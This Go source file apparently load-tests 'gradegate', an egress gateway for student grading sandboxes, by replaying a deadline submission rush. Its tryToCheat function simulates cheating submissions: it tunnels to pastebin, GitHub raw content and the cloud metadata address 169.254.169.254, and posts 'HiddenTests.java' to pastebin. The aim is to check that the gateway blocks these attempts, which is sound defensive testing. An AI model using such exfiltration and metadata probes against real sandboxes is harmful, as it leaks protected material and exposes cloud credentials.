// Command deadline replays an 11:59 PM submission rush against a running
// gradegate. Each submission is one grading sandbox that
//
//  1. cold-starts,
//  2. downloads the JUnit 5 build's dependencies (through the mirror, or
//     straight to Maven Central through CONNECT tunnels with -deps direct),
//  3. runs its tests, which for the weather project call Open-Meteo
//     (a few "heavy" submissions fetch 16 cities in parallel), and
//  4. for a few submissions, tries to cheat: post the hidden tests to a
//     pastebin, pull a solution from GitHub, or read the metadata server.
//
// Time is compressed: the whole submission window plays out in -window.
package main

import (
	"context"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"math/rand"
	"net/http"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"github.com/Manas2006/gradegate/internal/workload"
)

type result struct {
	Sandbox  string  `json:"sandbox"`
	Student  int     `json:"student"`
	Attempt  int     `json:"attempt"`
	StartSec float64 `json:"start_s"`
	EndSec   float64 `json:"end_s"`
	Status   string  `json:"status"`
	Stage    string  `json:"stage,omitempty"`
	Reason   string  `json:"reason,omitempty"`
	Heavy    bool    `json:"heavy,omitempty"`
	Cheater  bool    `json:"cheater,omitempty"`
	Blocked  int     `json:"blocked,omitempty"`
	Leaked   int     `json:"leaked,omitempty"`
}

type summary struct {
	Assignment   string          `json:"assignment"`
	Deps         string          `json:"deps"`
	Students     int             `json:"students"`
	Window       string          `json:"window"`
	Submissions  int             `json:"submissions"`
	Succeeded    int             `json:"succeeded"`
	FailedEgress int             `json:"failed_egress"`
	FailedOther  int             `json:"failed_other"`
	SuccessRate  float64         `json:"success_rate"`
	P50Sec       float64         `json:"p50_s"`
	P95Sec       float64         `json:"p95_s"`
	PeakRunning  int             `json:"peak_running"`
	CheatBlocked int             `json:"cheat_blocked"`
	CheatLeaked  int             `json:"cheat_leaked"`
	Gateway      json.RawMessage `json:"gateway_stats,omitempty"`
	Results      []result        `json:"results"`
}

var cities = [][2]string{
	{"30.27", "-97.74"}, {"29.76", "-95.37"}, {"32.78", "-96.80"}, {"29.42", "-98.49"},
	{"31.76", "-106.49"}, {"27.80", "-97.40"}, {"33.58", "-101.86"}, {"25.90", "-97.50"},
	{"47.37", "8.54"}, {"37.77", "-122.42"}, {"40.71", "-74.01"}, {"47.61", "-122.33"},
	{"41.88", "-87.63"}, {"34.05", "-118.24"}, {"28.54", "-81.38"}, {"30.42", "-87.22"},
}

type config struct {
	gateway, assignment, deps string
	parallel                  int
	testTime                  time.Duration
	heavy, cheaters           float64
	tls                       bool
}

func main() {
	var (
		gw         = flag.String("gateway", "127.0.0.1:8080", "gradegate address")
		assignment = flag.String("assignment", "project-weather", "assignment being graded")
		students   = flag.Int("students", 100, "students in the course")
		window     = flag.Duration("window", 60*time.Second, "submission window, ending at the deadline")
		deps       = flag.String("deps", "mirror", "dependency path: mirror or direct")
		parallel   = flag.Int("parallel", 4, "parallel dependency downloads per sandbox")
		testTime   = flag.Duration("test-time", 1500*time.Millisecond, "mean time spent running tests")
		heavy      = flag.Float64("heavy", 0.1, "share of weather submissions whose tests fetch 16 cities in parallel")
		cheaters   = flag.Float64("cheaters", 0.05, "share of submissions that try to exfiltrate tests or fetch solutions")
		tailShare  = flag.Float64("tail", 0.5, "share of first submissions in the last 10% of the window")
		resubmit   = flag.Float64("resubmit", 0.4, "chance of resubmitting after each attempt")
		seed       = flag.Int64("seed", 1, "random seed")
		out        = flag.String("out", "", "write full results JSON here")
		tlsMode    = flag.Bool("tls", false, "speak TLS through tunnels (with gradegate -real)")
	)
	report := flag.Bool("report", false, "print a comparison table for the result files given as arguments, then exit")
	flag.Parse()
	if *report {
		printReport(flag.Args())
		return
	}
	if *deps != "mirror" && *deps != "direct" {
		fmt.Fprintln(os.Stderr, "-deps must be mirror or direct")
		os.Exit(2)
	}
	cfg := config{gateway: *gw, assignment: *assignment, deps: *deps, parallel: *parallel,
		testTime: *testTime, heavy: *heavy, cheaters: *cheaters, tls: *tlsMode}

	subs := workload.DeadlineCurve{Students: *students, Window: *window, TailShare: *tailShare, ResubmitP: *resubmit, Seed: *seed}.Generate()
	fmt.Printf("deadline: %d submissions from %d students over %s  (assignment %s, deps via %s)\n",
		len(subs), *students, *window, *assignment, *deps)

	rng := rand.New(rand.NewSource(*seed + 7))
	type plan struct {
		sub            workload.Submission
		heavy, cheater bool
		cold, test     time.Duration
	}
	plans := make([]plan, len(subs))
	for i, s := range subs {
		plans[i] = plan{
			sub:     s,
			heavy:   rng.Float64() < *heavy,
			cheater: rng.Float64() < *cheaters,
			cold:    time.Duration(100+rng.Intn(200)) * time.Millisecond,
			test:    time.Duration(float64(*testTime) * (0.5 + rng.Float64())),
		}
	}

	start := time.Now()
	results := make([]result, len(plans))
	var running, done, okN, failN atomic.Int64
	var wg sync.WaitGroup
	for i, p := range plans {
		wg.Add(1)
		go func(i int, p plan) {
			defer wg.Done()
			time.Sleep(time.Until(start.Add(p.sub.At)))
			running.Add(1)
			r := runSandbox(cfg, p.sub, p.heavy, p.cheater, p.cold, p.test, start)
			running.Add(-1)
			done.Add(1)
			if r.Status == "ok" {
				okN.Add(1)
			} else {
				failN.Add(1)
			}
			results[i] = r
		}(i, p)
	}
	stop := make(chan struct{})
	go func() {
		t := time.NewTicker(time.Second)
		defer t.Stop()
		for {
			select {
			case <-stop:
				return
			case <-t.C:
				fmt.Printf("  t=%5.1fs  running=%3d  done=%d/%d  ok=%d  failed=%d\n",
					time.Since(start).Seconds(), running.Load(), done.Load(), len(plans), okN.Load(), failN.Load())
			}
		}
	}()
	wg.Wait()
	close(stop)

	s := summarize(results)
	s.Assignment, s.Deps, s.Students, s.Window = *assignment, *deps, *students, window.String()
	s.Gateway = fetchStats(*gw)
	printSummary(s)
	if *out != "" {
		os.MkdirAll(filepath.Dir(*out), 0o755)
		b, _ := json.MarshalIndent(s, "", "  ")
		if err := os.WriteFile(*out, b, 0o644); err != nil {
			fmt.Fprintln(os.Stderr, err)
		}
	}
}

func runSandbox(cfg config, sub workload.Submission, heavy, cheater bool, cold, test time.Duration, origin time.Time) (r result) {
	id := workload.Identity{Sandbox: fmt.Sprintf("s%03d-%d", sub.Student, sub.Attempt), Assignment: cfg.assignment}
	r = result{Sandbox: id.Sandbox, Student: sub.Student, Attempt: sub.Attempt, StartSec: time.Since(origin).Seconds(),
		Heavy: heavy && cfg.assignment == "project-weather", Cheater: cheater}
	// Named result: the deferred functions run after every return path.
	defer func() { r.EndSec = time.Since(origin).Seconds() }()
	defer endSandbox(cfg.gateway, id.Sandbox)

	ctx, cancel := context.WithTimeout(context.Background(), 60*time.Second)
	defer cancel()
	time.Sleep(cold)

	fail := func(stage string, err error) result {
		r.Status, r.Stage, r.Reason = "failed", stage, classify(err)
		return r
	}
	if err := fetchDeps(ctx, cfg, id); err != nil {
		return fail("deps", err)
	}
	if cfg.assignment == "project-weather" {
		n := 3
		if r.Heavy {
			n = len(cities)
		}
		if err := callForecasts(ctx, cfg, id, n, r.Heavy); err != nil {
			return fail("tests", err)
		}
	}
	time.Sleep(test)
	if cheater {
		r.Blocked, r.Leaked = tryToCheat(ctx, cfg, id)
	}
	r.Status = "ok"
	return r
}

func classify(err error) string {
	var ge *workload.GatewayError
	if errors.As(err, &ge) {
		if ge.Kind != "" {
			return ge.Kind
		}
		return fmt.Sprintf("gateway %d", ge.Status)
	}
	return "error: " + err.Error()
}

func scheme(cfg config) string {
	if cfg.tls {
		return "https"
	}
	return "http"
}

func fetchDeps(ctx context.Context, cfg config, id workload.Identity) error {
	paths := make(chan string)
	ctx, cancel := context.WithCancel(ctx)
	defer cancel()
	var client *http.Client
	if cfg.deps == "direct" {
		tr := workload.TunnelTransport(cfg.gateway, id, cfg.parallel)
		defer tr.CloseIdleConnections()
		client = &http.Client{Transport: tr}
	} else {
		client = &http.Client{}
	}
	var once sync.Once
	var firstErr error
	var wg sync.WaitGroup
	for w := 0; w < cfg.parallel; w++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for p := range paths {
				var url string
				if cfg.deps == "direct" {
					url = scheme(cfg) + "://repo.maven.apache.org:443/maven2/" + p
					if cfg.tls {
						url = "https://repo.maven.apache.org/maven2/" + p
					}
				} else {
					url = "http://" + cfg.gateway + "/maven2/" + p
				}
				if err := download(ctx, client, url, id, cfg.deps == "mirror"); err != nil {
					once.Do(func() { firstErr = err; cancel() })
				}
			}
		}()
	}
	for _, p := range workload.JUnit5Build {
		select {
		case paths <- p:
		case <-ctx.Done():
		}
		if ctx.Err() != nil {
			break
		}
	}
	close(paths)
	wg.Wait()
	return firstErr
}

func download(ctx context.Context, c *http.Client, url string, id workload.Identity, mirror bool) error {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, url, nil)
	if err != nil {
		return err
	}
	if mirror {
		req.Header.Set("Authorization", id.Basic())
	}
	resp, err := c.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	io.Copy(io.Discard, resp.Body)
	if resp.StatusCode != http.StatusOK {
		return &workload.GatewayError{Status: resp.StatusCode, Kind: resp.Header.Get("X-Gradegate-Error"), Target: url}
	}
	return nil
}

func callForecasts(ctx context.Context, cfg config, id workload.Identity, n int, parallel bool) error {
	conns := 1
	if parallel {
		conns = n
	}
	tr := workload.TunnelTransport(cfg.gateway, id, conns)
	defer tr.CloseIdleConnections()
	c := &http.Client{Transport: tr}
	get := func(i int) error {
		city := cities[i%len(cities)]
		url := fmt.Sprintf("%s://api.open-meteo.com:443/v1/forecast?latitude=%s&longitude=%s&hourly=temperature_2m",
			scheme(cfg), city[0], city[1])
		if cfg.tls {
			url = strings.Replace(url, ":443", "", 1)
		}
		return download(ctx, c, url, id, false)
	}
	if !parallel {
		for i := 0; i < n; i++ {
			if err := get(i); err != nil {
				return err
			}
		}
		return nil
	}
	errs := make(chan error, n)
	for i := 0; i < n; i++ {
		go func(i int) { errs <- get(i) }(i)
	}
	var first error
	for i := 0; i < n; i++ {
		if err := <-errs; err != nil && first == nil {
			first = err
		}
	}
	return first
}

// tryToCheat attempts three things a sandbox must never be able to do.
func tryToCheat(ctx context.Context, cfg config, id workload.Identity) (blocked, leaked int) {
	for _, target := range []string{"pastebin.com:443", "raw.githubusercontent.com:443", "169.254.169.254:80"} {
		c, err := workload.Connect(ctx, cfg.gateway, target, id)
		if err != nil {
			if workload.Denied(err) {
				blocked++
			}
			continue
		}
		leaked++
		io.WriteString(c, "POST /api/api_post.php HTTP/1.1\r\nHost: pastebin.com\r\nContent-Length: 18\r\nConnection: close\r\n\r\nHiddenTests.java\r\n")
		io.Copy(io.Discard, c)
		c.Close()
	}
	return blocked, leaked
}

func endSandbox(gw, id string) {
	req, _ := http.NewRequest(http.MethodPost, "http://"+gw+"/api/sandboxes/"+id+"/end", nil)
	if resp, err := http.DefaultClient.Do(req); err == nil {
		resp.Body.Close()
	}
}

func fetchStats(gw string) json.RawMessage {
	resp, err := http.Get("http://" + gw + "/api/stats")
	if err != nil {
		return nil
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(resp.Body)
	var v map[string]json.RawMessage
	if json.Unmarshal(b, &v) != nil {
		return nil
	}
	delete(v, "events")
	if p, ok := v["ports"]; ok {
		var pv map[string]any
		json.Unmarshal(p, &pv)
		delete(pv, "cells")
		v["ports"], _ = json.Marshal(pv)
	}
	out, _ := json.Marshal(v)
	return out
}

func summarize(rs []result) summary {
	s := summary{Submissions: len(rs), Results: rs}
	var durs []float64
	type edge struct {
		t float64
		d int
	}
	var edges []edge
	for _, r := range rs {
		switch {
		case r.Status == "ok":
			s.Succeeded++
			durs = append(durs, r.EndSec-r.StartSec)
		case r.Reason == "egress-exhausted":
			s.FailedEgress++
		default:
			s.FailedOther++
		}
		s.CheatBlocked += r.Blocked
		s.CheatLeaked += r.Leaked
		edges = append(edges, edge{r.StartSec, 1}, edge{r.EndSec, -1})
	}
	sort.Slice(edges, func(i, j int) bool {
		if edges[i].t == edges[j].t {
			return edges[i].d < edges[j].d
		}
		return edges[i].t < edges[j].t
	})
	cur := 0
	for _, e := range edges {
		cur += e.d
		if cur > s.PeakRunning {
			s.PeakRunning = cur
		}
	}
	if len(rs) > 0 {
		s.SuccessRate = float64(s.Succeeded) / float64(len(rs))
	}
	sort.Float64s(durs)
	if len(durs) > 0 {
		s.P50Sec = durs[len(durs)/2]
		s.P95Sec = durs[int(float64(len(durs)-1)*0.95)]
	}
	return s
}

func printSummary(s summary) {
	fmt.Println()
	fmt.Printf("  submissions          %d\n", s.Submissions)
	fmt.Printf("  succeeded            %d  (%.1f%%)\n", s.Succeeded, 100*s.SuccessRate)
	fmt.Printf("  failed: no egress    %d\n", s.FailedEgress)
	fmt.Printf("  failed: other        %d\n", s.FailedOther)
	fmt.Printf("  sandbox time         p50 %.2fs  p95 %.2fs\n", s.P50Sec, s.P95Sec)
	fmt.Printf("  peak concurrent      %d sandboxes\n", s.PeakRunning)
	fmt.Printf("  cheating attempts    %d blocked, %d leaked\n", s.CheatBlocked, s.CheatLeaked)
	var g struct {
		Info map[string]any `json:"info"`
		NAT  struct {
			PortsTotal      int    `json:"ports_total"`
			PeakActive      int    `json:"peak_active"`
			FailNoBlock     uint64 `json:"fail_no_block"`
			FailExhausted   uint64 `json:"fail_exhausted"`
			FailCap         uint64 `json:"fail_cap"`
			KernelConflicts uint64 `json:"kernel_conflicts"`
		} `json:"nat"`
		Mirror *struct {
			Hits            uint64 `json:"hits"`
			Misses          uint64 `json:"misses"`
			Coalesced       uint64 `json:"coalesced"`
			UpstreamFetches uint64 `json:"upstream_fetches"`
		} `json:"mirror"`
	}
	if json.Unmarshal(s.Gateway, &g) == nil && g.Info != nil {
		fmt.Printf("  gateway              strategy=%v  peak ports in use %d/%d  refusals: no-block %d, exhausted %d, cap %d  kernel conflicts %d\n",
			g.Info["strategy"], g.NAT.PeakActive, g.NAT.PortsTotal, g.NAT.FailNoBlock, g.NAT.FailExhausted, g.NAT.FailCap, g.NAT.KernelConflicts)
		if g.Mirror != nil {
			fmt.Printf("  mirror               %d hits, %d misses, %d coalesced, %d upstream fetches\n",
				g.Mirror.Hits, g.Mirror.Misses, g.Mirror.Coalesced, g.Mirror.UpstreamFetches)
		}
	}
}

// printReport renders a Markdown table comparing saved runs.
func printReport(files []string) {
	fmt.Println("| strategy | block / cap | deps | submissions | succeeded | failed: no egress | heavy tests passed | peak ports in use | p95 sandbox time | cheating blocked / leaked |")
	fmt.Println("|---|---|---|---:|---:|---:|---:|---:|---:|---:|")
	for _, f := range files {
		b, err := os.ReadFile(f)
		if err != nil {
			fmt.Fprintln(os.Stderr, err)
			continue
		}
		var s summary
		if err := json.Unmarshal(b, &s); err != nil {
			fmt.Fprintln(os.Stderr, f, err)
			continue
		}
		var g struct {
			Info map[string]any `json:"info"`
			NAT  struct {
				PortsTotal int `json:"ports_total"`
				PeakActive int `json:"peak_active"`
			} `json:"nat"`
		}
		json.Unmarshal(s.Gateway, &g)
		heavyOK, heavyN := 0, 0
		for _, r := range s.Results {
			if r.Heavy {
				heavyN++
				if r.Status == "ok" {
					heavyOK++
				}
			}
		}
		strategy := fmt.Sprint(g.Info["strategy"])
		if naive, _ := g.Info["naive_blocks"].(bool); naive && strategy != "pooled" {
			strategy += " (naive blocks)"
		}
		limits := fmt.Sprintf("%v / %v", g.Info["min_ports"], g.Info["max_ports"])
		switch strategy {
		case "static":
			limits = fmt.Sprintf("%v / -", g.Info["min_ports"])
		case "pooled":
			limits = fmt.Sprintf("- / %v", g.Info["max_ports"])
		}
		fmt.Printf("| %s | %s | %s | %d | %d (%.0f%%) | %d | %d/%d | %d/%d | %.2fs | %d / %d |\n",
			strategy, limits, s.Deps, s.Submissions, s.Succeeded, 100*s.SuccessRate, s.FailedEgress,
			heavyOK, heavyN, g.NAT.PeakActive, g.NAT.PortsTotal, s.P95Sec, s.CheatBlocked, s.CheatLeaked)
	}
}
